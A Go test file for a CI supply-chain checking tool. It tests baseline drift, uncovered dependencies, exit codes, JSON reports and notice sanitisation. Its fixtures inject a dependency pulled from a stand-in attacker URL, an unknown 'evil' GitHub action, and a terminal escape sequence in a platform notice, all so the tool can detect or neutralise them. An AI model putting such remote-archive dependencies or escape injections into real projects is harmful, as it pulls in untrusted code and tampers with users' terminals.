package main

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/data-insights-ai/rho-scg/internal/platform"
	"github.com/data-insights-ai/rho-scg/internal/project"
	"github.com/data-insights-ai/rho-scg/internal/report"
	"github.com/data-insights-ai/rho-scg/internal/scope"
	"github.com/data-insights-ai/rho-scg/internal/testutil"
	"github.com/data-insights-ai/rho-scg/manifest"
)

// project writes files into a new root and records its baseline against a
// platform that answers hash for everything.
type testProject struct {
	root, lock, workflows string
	hash                  string
	also                  string // more fields of every answer
	private               string // a name the platform does not know
}

func newProject(t *testing.T, files map[string]string) *testProject {
	t.Helper()
	p := &testProject{root: t.TempDir(), hash: "sha512-good"}
	p.lock = filepath.Join(p.root, "scg.lock")
	p.workflows = filepath.Join(p.root, ".github", "workflows")
	for name, content := range files {
		p.write(t, name, content)
	}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if !strings.HasPrefix(r.URL.Path, "/v1/resolve/") || r.Method != http.MethodGet {
			http.NotFound(w, r)
			return
		}
		if p.private != "" && strings.Contains(r.URL.Path, p.private) {
			http.NotFound(w, r)
			return
		}
		_, _ = fmt.Fprintf(w, `{"hash":%q,"algorithm":"sha256"%s}`, p.hash, p.also)
	}))
	t.Cleanup(srv.Close)
	t.Setenv("SCG_PLATFORM_URL", srv.URL)
	t.Setenv("SCG_CONFIG_DIR", t.TempDir())
	if err := doInit(t.Context(), slog.New(slog.DiscardHandler), p.root, p.workflows, p.lock, buildResolvers(), testutil.Signer(t)); err != nil {
		t.Fatal(err)
	}
	return p
}

func (p *testProject) write(t *testing.T, name, content string) {
	t.Helper()
	path := filepath.Join(p.root, name)
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
}

func (p *testProject) check(t *testing.T) (checkOutcome, int) {
	t.Helper()
	out, err := doCheckDetailed(context.Background(), slog.New(slog.DiscardHandler), p.root, p.workflows, p.lock, "")
	return out, exitCodeFor(err)
}

const ci = ".github/workflows/ci.yml"

func TestCheck_DoesNotPassWhatItDidNotCheck(t *testing.T) {
	p := newProject(t, map[string]string{
		ci:                             "jobs: {a: {steps: [{uses: actions/checkout@v4}, {uses: ./.github/actions/x}]}}",
		".github/actions/x/action.yml": "runs: {using: composite, steps: [{uses: actions/cache@v4}]}",
		"requirements.txt":             "boto3>=1.34\n",
		"yarn.lock":                    "# yarn",
	})
	out, code := p.check(t)
	if code != ExitClean || out.Total != 2 {
		t.Fatalf("unchanged project: exit %d, %d entries", code, out.Total)
	}
	if len(out.NotCovered) != 2 {
		t.Fatalf("not covered = %+v, want the range and yarn.lock", out.NotCovered)
	}

	// Something that cannot be recorded is as much a change as something that can.
	p.write(t, "requirements.txt", "boto3>=1.34\nevil @ https://evil.example/x.zip\n")
	if out, code := p.check(t); code != ExitFinding || len(out.Selection) != 1 || out.Selection[0].Kind != "uncovered" {
		t.Fatalf("new uncovered dependency: exit %d, %+v", code, out.Selection)
	}
	p.write(t, "requirements.txt", "boto3>=1.34\n")

	// So is one inside a local action.
	p.write(t, ".github/actions/x/action.yml", "runs: {using: composite, steps: [{uses: actions/cache@v4}, {uses: evil/action@v1}]}")
	if _, code := p.check(t); code != ExitFinding {
		t.Fatalf("new action in a local action: exit %d", code)
	}
	p.write(t, ".github/actions/x/action.yml", "runs: {using: composite, steps: [{uses: actions/cache@v4}]}")

	// A file that cannot be read leaves the check incomplete, but a drift found
	// in the rest is still a finding.
	p.write(t, ci, "jobs: [")
	if _, code := p.check(t); code != ExitOperational {
		t.Fatalf("unreadable workflow: exit %d, want %d", code, ExitOperational)
	}
	p.hash = "sha-two"
	if _, code := p.check(t); code != ExitFinding {
		t.Fatalf("drift beside an unreadable workflow: exit %d", code)
	}
}

// A changed dependency list is reported even when the platform cannot answer.
func TestCheck_FindingBeforeOutage(t *testing.T) {
	p := newProject(t, map[string]string{ci: "jobs: {a: {steps: [{uses: actions/checkout@v4}]}}"})
	p.write(t, ci, "jobs: {a: {steps: [{uses: actions/checkout@v4}, {uses: evil/action@v1}]}}")
	p.hash = "" // no digest: treated as drift or outage below
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) { w.WriteHeader(http.StatusUnauthorized) }))
	defer srv.Close()
	t.Setenv("SCG_PLATFORM_URL", srv.URL)
	if out, code := p.check(t); code != ExitFinding || len(out.Selection) != 1 {
		t.Fatalf("exit %d, %+v", code, out.Selection)
	}
}

// npm and PyPI may both have a name at one version. Each keeps its own digest.
func TestInit_SameReferenceInTwoEcosystems(t *testing.T) {
	root := t.TempDir()
	for name, content := range map[string]string{
		"requirements.txt":  "redis==4.0.0\n",
		"package-lock.json": `{"packages":{"node_modules/redis":{"version":"4.0.0"}}}`,
	} {
		if err := os.WriteFile(filepath.Join(root, name), []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = fmt.Fprintf(w, `{"hash":%q,"algorithm":"x"}`, strings.Split(r.URL.Path, "/")[3])
	}))
	defer srv.Close()
	t.Setenv("SCG_PLATFORM_URL", srv.URL)
	lock := filepath.Join(root, "scg.lock")
	if err := doInit(t.Context(), slog.New(slog.DiscardHandler), root, filepath.Join(root, "none"), lock, buildResolvers(), testutil.Signer(t)); err != nil {
		t.Fatal(err)
	}
	lf, err := manifest.ReadLockfile(lock)
	if err != nil {
		t.Fatal(err)
	}
	for _, p := range lf.Pipelines {
		for _, s := range p.Steps {
			for _, tool := range s.Tools {
				if tool.Hash != tool.Ecosystem {
					t.Errorf("%s of %s has the digest of %s", tool.Reference, tool.Ecosystem, tool.Hash)
				}
			}
		}
	}
}

func TestExitCodes_UsageAndOutage(t *testing.T) {
	ctx := t.Context()
	for _, args := range [][]string{{"--nope"}, {"extra"}, {"--timeout", "soon"}} {
		if code := exitCodeFor(runCheck(ctx, args)); code != ExitUsage {
			t.Errorf("check %v: exit %d, want %d", args, code, ExitUsage)
		}
	}
	if err := runCheck(ctx, []string{"-h"}); !errors.Is(err, flag.ErrHelp) {
		t.Errorf("-h: %v", err)
	}
	for _, err := range []error{platform.ErrUnavailable, platform.ErrRateLimited, platform.ErrNotEntitled, context.Canceled} {
		if code := exitCodeFor(fmt.Errorf("resolve: %w", err)); code != ExitOperational {
			t.Errorf("%v: exit %d", err, code)
		}
	}
}

func TestCheckJSON_NamesChangesAndWhatIsNotCovered(t *testing.T) {
	p := newProject(t, map[string]string{ci: "jobs: {a: {steps: [{uses: actions/checkout@v4}, {uses: '${{ matrix.x }}'}]}}"})
	p.write(t, "requirements.txt", "httpx==0.28.1\n")
	stdout := os.Stdout
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatal(err)
	}
	os.Stdout = w
	runErr := runCheck(t.Context(), []string{"--json", "--root", p.root, "--workflows", p.workflows, "--lockfile", p.lock})
	os.Stdout = stdout
	_ = w.Close()
	var buf bytes.Buffer
	_, _ = buf.ReadFrom(r)
	var res report.Document
	if err := json.Unmarshal(buf.Bytes(), &res); err != nil {
		t.Fatalf("%v in %s", err, buf.String())
	}
	if exitCodeFor(runErr) != ExitFinding || res.Status != "baseline_outdated" || len(res.Changes) != 1 || len(res.NotCovered) != 1 {
		t.Fatalf("result = %+v", res)
	}
}

// Two jobs may have a step of the same name; checking one of them silently
// would leave the other's secrets unchecked.
func TestFindStep(t *testing.T) {
	root := t.TempDir()
	if err := os.WriteFile(filepath.Join(root, "ci.yml"), []byte("jobs: {a: {steps: [{name: s, uses: o/one@v1}]}, b: {steps: [{name: s, uses: o/two@v1}]}}"), 0o600); err != nil {
		t.Fatal(err)
	}
	workflows, err := project.Read(root, root)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := scope.FindStep(workflows, "", "s"); exitCodeFor(err) != ExitUsage {
		t.Errorf("ambiguous step: %v", err)
	}
	if tool, err := scope.FindStep(workflows, "b", "s"); err != nil || tool.Reference != "o/two@v1" {
		t.Errorf("job b: %+v, %v", tool, err)
	}
}

// A notice is shown and never decides the exit code.
func TestCheck_ShowsNoticesAndPasses(t *testing.T) {
	p := newProject(t, map[string]string{ci: "jobs: {a: {steps: [{uses: actions/checkout@v4}]}}"})
	p.also = `,"notices":[{"kind":"new_publisher","detail":"published by \u001b[2Jmallory"}]`
	var out checkOutcome
	var code int
	printed := captureStdout(t, func() { out, code = p.check(t) })
	if code != ExitClean || len(out.Notices) != 1 || out.Notices[0].Reference != "actions/checkout@v4" {
		t.Fatalf("exit %d, notices %+v", code, out.Notices)
	}
	if !strings.Contains(printed, "mallory") || strings.Contains(printed, "\x1b[2J") {
		t.Fatalf("printed %q", printed)
	}
}
